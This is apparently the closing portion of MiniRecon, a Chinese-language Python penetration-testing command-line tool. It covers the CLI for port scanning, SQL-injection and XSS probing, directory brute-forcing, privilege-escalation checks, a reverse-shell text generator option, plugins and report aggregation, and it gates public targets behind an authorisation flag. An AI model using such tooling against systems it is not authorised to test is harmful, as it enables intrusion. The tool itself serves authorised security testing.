        findings = [item for item in deduped
                    if not str(item.get("type", "")).endswith("-none")
                    and item.get("type") != "banner-empty"]
        findings = sorted(findings, key=lambda item: SEVERITY_ORDER.get(item.get("severity", "info"), 9))
        benign_paths = {"/login", "/robots.txt", "/graphql", "/swagger.json",
                        "/actuator/env", "/actuator/heapdump", "/actuator/mappings", "/js/app.js"}
        findings = [item for item in findings
                    if not (item.get("type") == "dir-found"
                            and urllib.parse.urlparse(str(item.get("url", ""))).path in benign_paths)]

        plan, seen_plan = [], set()
        for item in findings:
            mapped = _audit_attack(item, target) or _flow_attack(item, target)
            if not mapped:
                continue
            key = (mapped.get("kind"), mapped.get("how"))
            if key in seen_plan:
                continue
            seen_plan.add(key)
            plan.append(mapped)
        def _plan_rank(entry: dict) -> int:
            can = str(entry.get("can", ""))
            if can.startswith("可以复现"):
                return 0
            if can.startswith("可以查看"):
                return 1
            if can.startswith("部分"):
                return 2
            return 3
        plan.sort(key=_plan_rank)
        plan = plan[:40]

        counts = {level: len([item for item in findings if item.get("severity") == level])
                  for level in ("high", "medium", "low", "info")}
        reproducible = len([item for item in plan if str(item.get("can", "")).startswith("可以复现")])
        summary = (f"高 {counts['high']} · 中 {counts['medium']} · 低 {counts['low']} · 信息 {counts['info']}"
                   f"；自动检出 {len(findings)} 项；可复现 {reproducible} 项")
        manual = _flow_manual(info, findings)
        result = {"target": target.url, "info": info, "findings": findings,
                  "plan": plan, "summary": summary, "manual": manual, "command": command}
        result["report"] = _flow_report_md(result)
        result["text"] = _flow_text(result)
        try:
            result["report_path"] = str(_flow_save(result))
        except Exception as exc:  # noqa: BLE001
            warn(f"报告保存失败：{exc}")
        return result
    finally:
        _TLS.headers = saved_headers


def cmd_flow(args) -> None:
    target = parse_target(args.url)
    ensure_scope(target, args.authorized, args.yes, "一键工作流")
    step(f"一键工作流 {target.url}")
    ports = parse_ports(args.ports) if args.ports else None
    command = "python3 minirecon.py " + " ".join(sys.argv[1:]) if sys.argv else "flow"
    result = flow_target(
        target.url, timeout=args.timeout, ports=ports,
        deep=not args.no_deep, do_whois=not args.no_whois,
        cookie=args.cookie or "", cookie_b=args.cookie_b or "",
        login_url=args.login or "", account_a=args.account_a or "",
        account_b=args.account_b or "", template=args.template or "",
        ids=args.ids or "", admin_paths=args.admin_paths or "",
        headers=_parse_header_list(args.header), command=command,
    )
    if args.json:
        print(json.dumps({key: value for key, value in result.items() if key != "report"},
                         ensure_ascii=False, indent=2))
    else:
        _out(result["text"])
    ok(f"报告与清单已保存：{result.get('report_path') or '-'}")


# ---------------------------------------------------------------- doctor


# ---------------------------------------------------------------- doctor

def cmd_doctor(_args) -> None:
    step("环境自检")
    python_ok = sys.version_info >= (3, 9)
    print(f"  {'✓' if python_ok else '!'} Python     {sys.version.split()[0]}", file=sys.stderr)
    for tool in ("sqlmap", "curl", "git"):
        path = shutil.which(tool)
        print(f"  {'✓' if path else '·'} {tool:<10} {path or '未安装'}", file=sys.stderr)
    port = 8765
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=0.4):
            print(f"  ✓ 靶场端口  {port} 已有服务在监听", file=sys.stderr)
    except Exception:
        print(f"  · 靶场端口  {port} 空闲", file=sys.stderr)
    print("", file=sys.stderr)
    if not shutil.which("sqlmap"):
        print("提示：没有 sqlmap 也能用内置 sqli 引擎；要跑 sqlmap 请 `brew install sqlmap`。",
              file=sys.stderr)
    print("本地靶场：python3 minirecon.py lab start", file=sys.stderr)


# ---------------------------------------------------------------- CLI

def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="minirecon.py",
        description="MiniRecon — 简易渗透测试工具箱（仅限授权目标）",
    )
    parser.add_argument("--version", action="version", version=f"MiniRecon {VERSION}")
    subparsers = parser.add_subparsers(dest="command", required=True)

    doctor = subparsers.add_parser("doctor", help="检查环境与依赖")
    doctor.set_defaults(func=cmd_doctor)

    scan = subparsers.add_parser("scan", help="端口扫描 + HTTP 指纹")
    scan.add_argument("target", nargs="?", help="IP、域名或 URL；用 -f 时可省略")
    scan.add_argument("--ports", default="", help="如 80,443,8000-8100；默认常见端口")
    scan.add_argument("--timeout", type=float, default=1.0, help="单口超时秒数（默认 1.0）")
    scan.add_argument("--authorized", action="store_true", help="声明对公网目标有授权")
    scan.add_argument("--yes", action="store_true", help="跳过交互确认（仍须 --authorized）")
    scan.add_argument("--json", action="store_true", help="stdout 输出 JSON")
    scan.add_argument("-f", "--targets", help="批量目标文件：一行一个，忽略 # 注释")
    scan.add_argument("--cookie", default="", help="整批共用的 Cookie")
    scan.add_argument("--header", action="append", default=[], help="额外请求头，可重复")
    scan.set_defaults(func=cmd_scan)

    sqli = subparsers.add_parser("sqli", help="SQL 注入检测（内置引擎）")
    sqli.add_argument("url", help="带参数的 URL，或含表单的页面")
    sqli.add_argument("--timeout", type=float, default=8.0, help="单请求超时秒数（默认 8）")
    sqli.add_argument("--no-forms", action="store_true", help="不测试页面里的表单")
    sqli.add_argument("--authorized", action="store_true", help="声明对公网目标有授权")
    sqli.add_argument("--yes", action="store_true", help="跳过交互确认（仍须 --authorized）")
    sqli.add_argument("--json", action="store_true", help="stdout 输出 JSON")
    sqli.set_defaults(func=cmd_sqli)

    sqlmap = subparsers.add_parser("sqlmap", help="调用上游 sqlmap 深挖")
    sqlmap.add_argument("url", help="目标 URL")
    sqlmap.add_argument("--data", default="", help="POST 数据")
    sqlmap.add_argument("--cookie", default="", help="Cookie")
    sqlmap.add_argument("--args", default="", help='透传给 sqlmap 的参数，如 "--dbs --tables"')
    sqlmap.add_argument("--level", type=int, default=1, choices=range(1, 6))
    sqlmap.add_argument("--risk", type=int, default=1, choices=range(1, 4))
    sqlmap.add_argument("--authorized", action="store_true", help="声明对公网目标有授权")
    sqlmap.add_argument("--yes", action="store_true", help="跳过交互确认（仍须 --authorized）")
    sqlmap.set_defaults(func=cmd_sqlmap)

    lab = subparsers.add_parser("lab", help="本地 SQL 注入靶场")
    lab.add_argument("action", choices=["start", "reset"], help="start 启动 / reset 重置数据")
    lab.add_argument("--port", type=int, default=8765)
    lab.add_argument("--reset", action="store_true", help="启动前重置数据")
    lab.set_defaults(func=cmd_lab)

    web = subparsers.add_parser("web", help="启动本地可视化控制台")
    web.add_argument("--host", default="127.0.0.1", help="监听地址（默认只绑本机）")
    web.add_argument("--port", type=int, default=8764, help="端口（默认 8764）")
    web.add_argument("--no-open", action="store_true", help="不自动打开浏览器")
    web.set_defaults(func=cmd_web)

    dns = subparsers.add_parser("dns", help="DNS 解析 / 反向解析")
    dns.add_argument("host", help="域名或 IP")
    dns.add_argument("--json", action="store_true", help="输出 JSON")
    dns.set_defaults(func=cmd_dns)

    fingerprint_parser = subparsers.add_parser("fingerprint", help="HTTP 指纹与安全头")
    fingerprint_parser.add_argument("url", nargs="?", help="目标 URL；用 -f 时可省略")
    fingerprint_parser.add_argument("--timeout", type=float, default=8.0)
    fingerprint_parser.add_argument("--authorized", action="store_true")
    fingerprint_parser.add_argument("--yes", action="store_true")
    fingerprint_parser.add_argument("--json", action="store_true")
    fingerprint_parser.add_argument("-f", "--targets", help="批量目标文件：一行一个，忽略 # 注释")
    fingerprint_parser.add_argument("--cookie", default="", help="整批共用的 Cookie")
    fingerprint_parser.add_argument("--header", action="append", default=[], help="额外请求头，可重复")
    fingerprint_parser.set_defaults(func=cmd_fingerprint)

    dirb = subparsers.add_parser("dirb", help="目录 / 敏感文件探测")
    dirb.add_argument("url", nargs="?", help="目标 URL；用 -f 时可省略")
    dirb.add_argument("--timeout", type=float, default=6.0)
    dirb.add_argument("--threads", type=int, default=16)
    dirb.add_argument("-w", "--wordlist", help="自定义词表文件（一行一个，# 开头忽略）")
    dirb.add_argument("--authorized", action="store_true")
    dirb.add_argument("--yes", action="store_true")
    dirb.add_argument("--json", action="store_true")
    dirb.add_argument("-f", "--targets", help="批量目标文件：一行一个，忽略 # 注释")
    dirb.add_argument("--cookie", default="", help="整批共用的 Cookie")
    dirb.add_argument("--header", action="append", default=[], help="额外请求头，可重复")
    dirb.set_defaults(func=cmd_dirb)

    ssl_parser = subparsers.add_parser("ssl", help="HTTPS 证书信息")
    ssl_parser.add_argument("host", help="域名")
    ssl_parser.add_argument("--port", type=int, default=443)
    ssl_parser.add_argument("--json", action="store_true")
    ssl_parser.set_defaults(func=cmd_ssl)

    xss = subparsers.add_parser("xss", help="反射型 XSS 检测")
    xss.add_argument("url", nargs="?", help="目标 URL；用 -f 时可省略")
    xss.add_argument("--timeout", type=float, default=8.0)
    xss.add_argument("--authorized", action="store_true")
    xss.add_argument("--yes", action="store_true")
    xss.add_argument("--json", action="store_true")
    xss.add_argument("-f", "--targets", help="批量目标文件：一行一个，忽略 # 注释")
    xss.add_argument("--cookie", default="", help="整批共用的 Cookie")
    xss.add_argument("--header", action="append", default=[], help="额外请求头，可重复")
    xss.set_defaults(func=cmd_xss)

    cors = subparsers.add_parser("cors", help="CORS 配置检测")
    cors.add_argument("url", nargs="?", help="目标 URL；用 -f 时可省略")
    cors.add_argument("--timeout", type=float, default=8.0)
    cors.add_argument("--authorized", action="store_true")
    cors.add_argument("--yes", action="store_true")
    cors.add_argument("--json", action="store_true")
    cors.add_argument("-f", "--targets", help="批量目标文件：一行一个，忽略 # 注释")
    cors.add_argument("--cookie", default="", help="整批共用的 Cookie")
    cors.add_argument("--header", action="append", default=[], help="额外请求头，可重复")
    cors.set_defaults(func=cmd_cors)

    codec = subparsers.add_parser("codec", help="哈希 / Base64 / URL / Hex / ROT13")
    codec.add_argument("text", help="要处理的文本")
    codec.add_argument("--op", default="sha256",
                       choices=["md5", "sha1", "sha256", "sha512", "base64", "base64-decode",
                                "url", "url-decode", "hex", "hex-decode", "rot13"])
    codec.add_argument("--json", action="store_true")
    codec.set_defaults(func=cmd_codec)

    jwt = subparsers.add_parser("jwt", help="解码 JWT（不校验签名）")
    jwt.add_argument("token", help="JWT 字符串")
    jwt.add_argument("--json", action="store_true")
    jwt.set_defaults(func=cmd_jwt)

    payload = subparsers.add_parser("payload", help="生成反向 shell 文本（仅授权目标）")
    payload.add_argument("--lhost", required=True, help="你的监听地址")
    payload.add_argument("--lport", type=int, default=4444)
    payload.add_argument("--json", action="store_true")
    payload.set_defaults(func=cmd_payload)

    net = subparsers.add_parser("net", help="ping / traceroute / whois")
    net.add_argument("action", choices=["ping", "traceroute", "whois"])
    net.add_argument("host", help="域名或 IP")
    net.add_argument("--json", action="store_true")
    net.set_defaults(func=cmd_net)

    subdomain = subparsers.add_parser("subdomain", help="子域名枚举（DNS 字典）")
    subdomain.add_argument("domain", help="根域名，如 example.com")
    subdomain.add_argument("--timeout", type=float, default=2.0, help="单次解析超时秒数")
    subdomain.add_argument("--threads", type=int, default=16)
    subdomain.add_argument("-w", "--wordlist", help="自定义子域词表文件（一行一个）")
    subdomain.add_argument("--authorized", action="store_true", help="声明对公网目标有授权")
    subdomain.add_argument("--yes", action="store_true", help="跳过交互确认（仍须 --authorized）")
    subdomain.add_argument("--json", action="store_true", help="stdout 输出 JSON")
    subdomain.set_defaults(func=cmd_subdomain)

    leak = subparsers.add_parser("leak", help="页面信息泄露检测（key / 私钥 / 注释口令）")
    leak.add_argument("url", nargs="?", help="目标 URL；用 -f 时可省略")
    leak.add_argument("--timeout", type=float, default=8.0)
    leak.add_argument("--authorized", action="store_true")
    leak.add_argument("--yes", action="store_true")
    leak.add_argument("--json", action="store_true")
    leak.add_argument("-f", "--targets", help="批量目标文件：一行一个，忽略 # 注释")
    leak.add_argument("--cookie", default="", help="整批共用的 Cookie")
    leak.add_argument("--header", action="append", default=[], help="额外请求头，可重复")
    leak.set_defaults(func=cmd_leak)

    redirect = subparsers.add_parser("redirect", help="开放重定向检测")
    redirect.add_argument("url", help="目标 URL（带参数）")
    redirect.add_argument("--timeout", type=float, default=8.0)
    redirect.add_argument("--authorized", action="store_true")
    redirect.add_argument("--yes", action="store_true")
    redirect.add_argument("--json", action="store_true")
    redirect.set_defaults(func=cmd_redirect)

    tlsconf = subparsers.add_parser("tlsconf", help="TLS 协议 / 弱套件检查")
    tlsconf.add_argument("host", nargs="?", help="域名或 IP；用 -f 时可省略")
    tlsconf.add_argument("--port", type=int, default=443)
    tlsconf.add_argument("--timeout", type=float, default=15.0)
    tlsconf.add_argument("--json", action="store_true")
    tlsconf.add_argument("-f", "--targets", help="批量目标文件：一行一个，忽略 # 注释")
    tlsconf.add_argument("--cookie", default="", help="整批共用的 Cookie")
    tlsconf.add_argument("--header", action="append", default=[], help="额外请求头，可重复")
    tlsconf.set_defaults(func=cmd_tlsconf)

    banner = subparsers.add_parser("banner", help="服务 banner 抓取")
    banner.add_argument("target", help="IP、域名或 URL")
    banner.add_argument("--ports", default="", help="如 22,80,6379；默认常见端口")
    banner.add_argument("--timeout", type=float, default=3.0)
    banner.add_argument("--authorized", action="store_true")
    banner.add_argument("--yes", action="store_true")
    banner.add_argument("--json", action="store_true")
    banner.set_defaults(func=cmd_banner)

    expose = subparsers.add_parser("expose", help="暴露面自检（PTR / WHOIS / 端口 / banner）")
    expose.add_argument("host", nargs="?", help="自己的域名或公网 IP；用 -f 时可省略")
    expose.add_argument("--ports", default="", help="只测这些端口，如 22,80,443")
    expose.add_argument("--timeout", type=float, default=4.0)
    expose.add_argument("--authorized", action="store_true")
    expose.add_argument("--yes", action="store_true")
    expose.add_argument("--json", action="store_true")
    expose.add_argument("-f", "--targets", help="批量目标文件：一行一个，忽略 # 注释")
    expose.add_argument("--cookie", default="", help="整批共用的 Cookie")
    expose.add_argument("--header", action="append", default=[], help="额外请求头，可重复")
    expose.set_defaults(func=cmd_expose)

    shodan = subparsers.add_parser(
        "shodan", help="Shodan 公开索引查询（免费、免注册、不向目标发包）")
    shodan.add_argument("host", help="IP 或域名；填 self 查自己的公网出口 IP")
    shodan.add_argument("--timeout", type=float, default=8.0,
                        help="访问 InternetDB 的超时秒数（和目标无关）")
    shodan.add_argument("--no-cache", action="store_true", help="跳过本地缓存，强制重新查")
    shodan.add_argument("--json", action="store_true")
    shodan.set_defaults(func=cmd_shodan)

    assets = subparsers.add_parser("assets", help="资产库：历史快照与变更 diff（自动入库）")
    assets_sub = assets.add_subparsers(dest="action", required=True, metavar="{list,show,diff,prune}")
    assets_overview_parser = assets_sub.add_parser("overview", help="跨目标总览：端口/服务分布")
    assets_overview_parser.add_argument("--limit", type=int, default=40, help="最多列多少台主机")
    assets_overview_parser.set_defaults(func=cmd_assets, action="overview")

    assets_list = assets_sub.add_parser("list", help="列出有快照的目标")
    assets_list.add_argument("--limit", type=int, default=50)
    assets_list.set_defaults(func=cmd_assets)
    assets_show = assets_sub.add_parser("show", help="某个目标的快照历史")
    assets_show.add_argument("host")
    assets_show.add_argument("--limit", type=int, default=10)
    assets_show.set_defaults(func=cmd_assets)
    assets_diff = assets_sub.add_parser("diff", help="最近两张快照比差异")
    assets_diff.add_argument("host")
    assets_diff.add_argument("--source", default=None,
                             help="只比某个来源（scan / banner / expose），默认跟随最近一张快照")
    assets_diff.add_argument("--json", action="store_true")
    assets_diff.set_defaults(func=cmd_assets)
    assets_search_p = assets_sub.add_parser("search", help="跨目标搜索端口 / 服务 / banner")
    assets_search_p.add_argument("keyword", help="关键词，如 443、nginx、title")
    assets_search_p.add_argument("--limit", type=int, default=30)
    assets_search_p.set_defaults(func=cmd_assets)
    assets_trend = assets_sub.add_parser("trend", help="某个目标最近几次快照的变化趋势")
    assets_trend.add_argument("host")
    assets_trend.add_argument("--limit", type=int, default=8)
    assets_trend.set_defaults(func=cmd_assets)
    assets_prune = assets_sub.add_parser("prune", help="每个目标只保留最近 N 张快照")
    assets_prune.add_argument("--keep", type=int, default=20)
    assets_prune.add_argument("--host", default=None)
    assets_prune.set_defaults(func=cmd_assets)

    plugins = subparsers.add_parser("plugins", help="列出可用的 JSON 插件")
    plugins.add_argument("--json", action="store_true", help="输出 JSON")
    plugins.set_defaults(func=cmd_plugins)

    plugin = subparsers.add_parser("plugin", help="运行单个插件（plugins/*.json）")
    plugin.add_argument("plugin_id", help="插件 id，见 `plugins` 输出")
    plugin.add_argument("target", help="目标 URL / IP:端口")
    plugin.add_argument("--timeout", type=float, default=8.0, help="单请求超时秒数")
    plugin.add_argument("--json", action="store_true", help="输出 JSON")
    plugin.add_argument("-y", "--yes", action="store_true", help="跳过交互确认")
    plugin.add_argument("--authorized", action="store_true", help="确认目标已获授权")
    plugin.set_defaults(func=cmd_plugin)

    audit = subparsers.add_parser("audit", help="一键体检：信息收集 + 漏洞检测 + 攻击面 / 可复现性")
    audit.add_argument("url", help="目标 URL，如 http://127.0.0.1:8765/")
    audit.add_argument("--timeout", type=float, default=8.0, help="单请求超时秒数（默认 8）")
    audit.add_argument("--ports", default="", help="只测这些端口，如 80,443；默认常见端口")
    audit.add_argument("--no-deep", action="store_true", help="跳过目录爆破 / XSS / SQL 注入深挖")
    audit.add_argument("--no-whois", action="store_true", help="跳过 WHOIS 查询")
    audit.add_argument("--authorized", action="store_true", help="声明对公网目标有授权")
    audit.add_argument("--yes", action="store_true", help="跳过交互确认（仍须 --authorized）")
    audit.add_argument("--json", action="store_true", help="stdout 输出 JSON")
    audit.add_argument("--plugins", action="store_true", help="额外跑 plugins/ 里 group=web 的插件")
    audit.set_defaults(func=cmd_audit)

    assess = subparsers.add_parser("assess", help="一次评估：多目标跑一轮，合成一份汇总报告")
    assess.add_argument("targets", nargs="*", help="目标（IP / 域名 / URL，可多个）")
    assess.add_argument("-f", "--targets-file", help="目标文件，一行一个（# 开头忽略）")
    assess.add_argument("--ports", help="端口列表，如 80,443,8000-8100")
    assess.add_argument("--timeout", type=float, default=8.0, help="单请求超时秒数")
    assess.add_argument("--no-deep", action="store_true", help="跳过目录探测与注入验证")
    assess.add_argument("--no-whois", action="store_true", help="跳过 WHOIS")
    assess.add_argument("--json", action="store_true", help="输出 JSON")
    assess.add_argument("-y", "--yes", action="store_true", help="跳过交互确认")
    assess.add_argument("--authorized", action="store_true", help="确认目标已获授权")
    assess.set_defaults(func=cmd_assess)

    flow = subparsers.add_parser("flow", help="一键工作流：画像 + 检测 + 登录态 + 双账号越权 + 接口发现 + 报告草稿")

    flow.add_argument("url", help="目标 URL，如 http://127.0.0.1:8765/")
    flow.add_argument("--timeout", type=float, default=8.0, help="单请求超时秒数（默认 8）")
    flow.add_argument("--ports", default="", help="只测这些端口，如 80,443；默认常见端口")
    flow.add_argument("--no-deep", action="store_true", help="跳过目录爆破 / XSS / SQL 注入深挖")
    flow.add_argument("--no-whois", action="store_true", help="跳过 WHOIS 查询")
    flow.add_argument("--cookie", default="", help="已登录的 Cookie，如 PHPSESSID=abc")
    flow.add_argument("--cookie-b", default="", help="第二个账号的 Cookie（用于越权对比）")
    flow.add_argument("--login", default="", help="登录表单地址；给了它才会自动登录")
    flow.add_argument("--account-a", default="", help="账号 A，格式 user:pass")
    flow.add_argument("--account-b", default="", help="账号 B，格式 user:pass（用于越权）")
    flow.add_argument("--template", default="", help="带 {id} 的资源 URL，如 http://host/api/orders?id={id}")
    flow.add_argument("--ids", default="", help="模板里 {id} 的取值，如 1-20,32")
    flow.add_argument("--admin-paths", default="", help="低权/匿名不该访问的路径，逗号分隔")
    flow.add_argument("--header", action="append", default=[], help='额外请求头 "Name: value"，可重复')
    flow.add_argument("--authorized", action="store_true", help="声明对公网目标有授权")
    flow.add_argument("--yes", action="store_true", help="跳过交互确认（仍须 --authorized）")
    flow.add_argument("--json", action="store_true", help="stdout 输出 JSON")
    flow.set_defaults(func=cmd_flow)

    report = subparsers.add_parser("report", help="把已有报告渲染成单文件 HTML（可 --open）")
    report.add_argument("path", nargs="?", default="", help="报告 JSON 路径；省略则用最新一份")
    report.add_argument("--all", action="store_true", help="渲染 reports/ 下全部报告")
    report.add_argument("--open", action="store_true", help="生成后用默认浏览器打开")
    report.add_argument("--lang", choices=["zh", "en"], default=LANG, help="报告语言（默认跟随 MINIRECON_LANG）")
    report.set_defaults(func=cmd_report)

    return parser


def _normalize_argv(argv: list) -> list:
    """`--args "--dbs --tables"` 的值以 - 开头，argparse 会误当成选项；合并成 --args=..."""
    merged = []
    index = 0
    while index < len(argv):
        if argv[index] == "--args" and index + 1 < len(argv):
            merged.append("--args=" + argv[index + 1])
            index += 2
            continue
        merged.append(argv[index])
        index += 1
    return merged


# ---------------------------------------------------------------- 一次评估，一份报告


def assessment_run(targets: list, timeout: float = 8.0, ports: list | None = None,
                   deep: bool = True, do_whois: bool = True) -> dict:
    """多目标各跑一轮体检，结果合成一份汇总（不额外发包，全是 audit 已有的检查）。"""
    rows, findings, steps = [], [], []
    for raw in targets:
        target = parse_target(raw)
        started = time.time()
        items: list = []
        error = ""
        try:
            audit = audit_target(target.url, timeout=timeout, ports=ports,
                                 deep=deep, do_whois=do_whois)
            items = list(audit.get("findings") or [])
        except (SystemExit, Exception) as exc:  # noqa: BLE001
            error = f"{type(exc).__name__}: {exc}"
        counts = {level: 0 for level in ("high", "medium", "low", "info")}
        for finding in items:
            severity = str(finding.get("severity") or "info")
            counts[severity if severity in counts else "info"] += 1
            finding["target"] = target.url
        findings.extend(items)
        try:
            diff = assets_diff(target.host)
            changes = diff.get("summary") or diff.get("note") or ""
        except Exception:  # noqa: BLE001
            changes = ""
        seconds = round(time.time() - started, 2)
        rows.append({"target": target.url, "seconds": seconds, "findings": len(items),
                     "changes": changes or "—", **counts})
        steps.append({"target": target.url, "findings": len(items), "seconds": seconds,
                      "changes": changes, "error": error})

    findings.sort(key=lambda item: SEVERITY_ORDER.get(item.get("severity", "info"), 9))
    label = f"{len(targets)} 个目标"
    counts = {level: sum(row[level] for row in rows)
              for level in ("high", "medium", "low", "info")}
    summary = (f"高 {counts['high']} · 中 {counts['medium']} · 低 {counts['low']} · 信息 {counts['info']}"
               f"；{label}，共检出 {len(findings)} 项")
    return {"target": label, "targets": [row["target"] for row in rows],
            "findings": findings, "summary": summary,
            "assessment": {"targets": rows, "steps": steps}}


def cmd_assess(args) -> None:
    raw_targets = list(args.targets or [])
    if args.targets_file:
        file = Path(args.targets_file).expanduser()
        if not file.is_file():
            raise SystemExit(f"目标文件不存在：{file}")
        for line in file.read_text(encoding="utf-8", errors="replace").splitlines():
            line = line.strip()
            if line and not line.startswith("#"):
                raw_targets.append(line)
    targets, seen = [], set()
    for raw in raw_targets:
        if raw in seen:
            continue
        seen.add(raw)
        targets.append(raw)
    if not targets:
        raise SystemExit("至少给一个目标，或用 -f 指定目标文件")
    for raw in targets:
        ensure_scope(parse_target(raw), args.authorized, args.yes, "一次评估")
    step(f"一次评估：{len(targets)} 个目标")
    ports = parse_ports(args.ports) if args.ports else None
    result = assessment_run(targets, timeout=args.timeout, ports=ports,
                            deep=not args.no_deep, do_whois=not args.no_whois)
    if args.json:
        print(json.dumps(result, ensure_ascii=False, indent=2))
    else:
        _out(result["summary"])
        _out("")
        _out(f"  {'目标':<28}{'高':>3}{'中':>4}{'低':>4}{'信息':>5}{'发现':>5}{'耗时':>8}")
        for row in result["assessment"]["targets"]:
            _out(f"  {row['target']:<28}{row['high']:>3}{row['medium']:>4}"
                 f"{row['low']:>4}{row['info']:>5}{row['findings']:>5}{row['seconds']:>7}s")
        for item in result["assessment"]["steps"]:
            if item.get("error"):
                warn(f"{item['target']} 检查出错：{item['error']}")
    path = save_report("assessment", result["target"], result["findings"],
                       meta={"assessment": result["assessment"], "targets": result["targets"]})
    report_path = path.replace(".json", ".html")
    _out("")
    _out(f"汇总报告  {report_path}")
    _out(f"JSON     {path}")


# ---------------------------------------------------------------- 插件
#
# 插件是「描述」不是「代码」：一个 JSON 文件说清楚请求哪条路径、命中什么就算发现问题。
# 这样加检查项不用改 Python，也不用信任别人写的可执行代码。

PLUGIN_DIR = BASE_DIR / "plugins"
_PLUGIN_CACHE: dict = {}


def load_plugins(force: bool = False) -> dict:
    """读 plugins/*.json；坏文件只警告不中断，id 重复时后来的覆盖不了先来的。"""
    global _PLUGIN_CACHE
    if _PLUGIN_CACHE and not force:
        return _PLUGIN_CACHE
    plugins, errors = {}, []
    if PLUGIN_DIR.is_dir():
        for path in sorted(PLUGIN_DIR.glob("*.json")):
            try:
                spec = json.loads(path.read_text(encoding="utf-8"))
                if not isinstance(spec, dict) or not spec.get("id"):
                    raise ValueError("缺少 id")
                if not isinstance(spec.get("requests"), list) or not spec["requests"]:
                    raise ValueError("缺少 requests")
                for request in spec["requests"]:
                    if not isinstance(request, dict) or not request.get("path"):
                        raise ValueError("requests 里每项都要有 path")
                spec.setdefault("name", spec["id"])
                spec.setdefault("severity", "info")
                spec.setdefault("group", "web")
                spec["_file"] = path.name
                if spec["id"] in plugins:
                    errors.append(f"{path.name}: id「{spec['id']}」重复，忽略")
                    continue
                plugins[spec["id"]] = spec
            except Exception as exc:  # noqa: BLE001
                errors.append(f"{path.name}: {exc}")
    _PLUGIN_CACHE = plugins
    for message in errors:
        warn(f"插件读取失败：{message}")
    return plugins


def _as_list(value) -> list:
    if value is None:
        return []
    return value if isinstance(value, list) else [value]


def _plugin_matches(spec: dict, response) -> list:
    """返回命中的证据行；空列表表示不匹配。"""
    match = spec.get("match") or {}
    body = response.body or ""
    headers_text = "\n".join(f"{key}: {value}" for key, value in (response.headers or {}).items())

    statuses = match.get("status")
    if statuses is not None:
        wanted = statuses if isinstance(statuses, list) else [statuses]
        if response.status not in [int(item) for item in wanted]:
            return []

    def _regex_hit(pattern, text):
        found = re.search(pattern, text, re.MULTILINE)
        return found.group(0)[:120] if found else ""

    evidence = []
    for pattern in _as_list(match.get("body_regex")):
        hit = _regex_hit(pattern, body)
        if not hit:
            return []
        evidence.append(hit)
    for pattern in _as_list(match.get("header_regex")):
        hit = _regex_hit(pattern, headers_text)
        if not hit:
            return []
        evidence.append(hit)
    for pattern in _as_list(match.get("body_absent")):
        if re.search(pattern, body, re.MULTILINE):
            return []
    if not evidence and statuses is not None:
        evidence.append(f"HTTP {response.status}")
    return evidence


def plugin_run(spec: dict, target, timeout: float = 8.0) -> list:
    findings = []
    for request in spec["requests"]:
        url = urllib.parse.urljoin(target.url, str(request["path"]))
        method = str(request.get("method", "GET")).upper()
        try:
            response = http_request(url, method=method, timeout=timeout)
        except Exception as exc:  # noqa: BLE001
            findings.append({
                "type": f"plugin-{spec['id']}", "severity": "info",
                "title": f"插件 {spec['name']}：请求失败",
                "detail": f"{url} 请求失败：{exc}",
                "plugin": spec["id"], "path": request["path"], "hint": spec.get("hint", ""),
            })
            continue
        evidence = _plugin_matches(spec, response)
        if not evidence:
            continue
        findings.append({
            "type": f"plugin-{spec['id']}",
            "severity": str(spec.get("severity", "info")),
            "title": spec.get("finding_title") or spec["name"],
            "detail": (f"{request['path']} → HTTP {response.status}；证据：{evidence[0]}"
                       if evidence else f"{request['path']} 命中规则"),
            "plugin": spec["id"], "path": request["path"], "status": response.status,
            "evidence": evidence, "hint": spec.get("hint", ""),
            "url": url,
        })
    return findings


def cmd_plugins(args) -> None:
    plugins = load_plugins()
    if args.json:
        print(json.dumps([{k: v for k, v in spec.items() if not k.startswith("_")}
                          for spec in plugins.values()], ensure_ascii=False, indent=2))
        return
    if not plugins:
        _out(f"plugins/ 里还没有插件。放一个 .json 进去，用 `plugins` 看列表。")
        return
    _out(f"{len(plugins)} 个插件（{PLUGIN_DIR}）")
    _out(f"  {'id':<22}{'级别':<8}{'分组':<8}名称")
    for spec in plugins.values():
        _out(f"  {spec['id']:<22}{spec['severity']:<8}{spec['group']:<8}{spec['name']}")


def cmd_plugin(args) -> None:
    plugins = load_plugins()
    spec = plugins.get(args.plugin_id)
    if not spec:
        raise SystemExit(f"没有这个插件：{args.plugin_id}。用 `plugins` 看可用列表。")
    target = parse_target(args.target)
    ensure_scope(target, args.authorized, args.yes, f"插件 {spec['name']}")
    step(f"插件 {spec['name']} → {target.url}")
    findings = plugin_run(spec, target, timeout=args.timeout)
    if args.json:
        print(json.dumps({"plugin": spec["id"], "target": target.url, "findings": findings},
                         ensure_ascii=False, indent=2))
    else:
        if not findings:
            _out("没有命中。")
        for finding in findings:
            _out(f"  [{finding['severity']:<6}] {finding['title']}")
            _out(f"           {finding['detail']}")
    save_report(f"plugin-{spec['id']}", target.url, findings)


def main(argv=None) -> int:
    global _HUMAN
    parser = build_parser()
    raw_argv = _normalize_argv(list(sys.argv[1:] if argv is None else argv))
    args = parser.parse_args(raw_argv)
    if getattr(args, "json", False):
        _HUMAN = False
    global _HTTP_COOKIE
    if getattr(args, "cookie", ""):
        _HTTP_COOKIE = args.cookie
    for raw_header in getattr(args, "header", []) or []:
        if ":" in raw_header:
            key, value = raw_header.split(":", 1)
            _HTTP_HEADERS[key.strip()] = value.strip()
    if getattr(args, "targets", None) and args.command != "assess":
        attr = BATCH_MODULES.get(args.command)
        if not attr:
            parser.error(f"{args.command} 不支持 --targets")
        try:
            run_batch(args, attr, args.func, args.command)
        except KeyboardInterrupt:
            print("\n已中断。", file=sys.stderr)
            return 130
        return 0
    try:
        args.func(args)
    except KeyboardInterrupt:
        print("\n已中断。", file=sys.stderr)
        return 130
    return 0


if __name__ == "__main__":
    sys.exit(main())
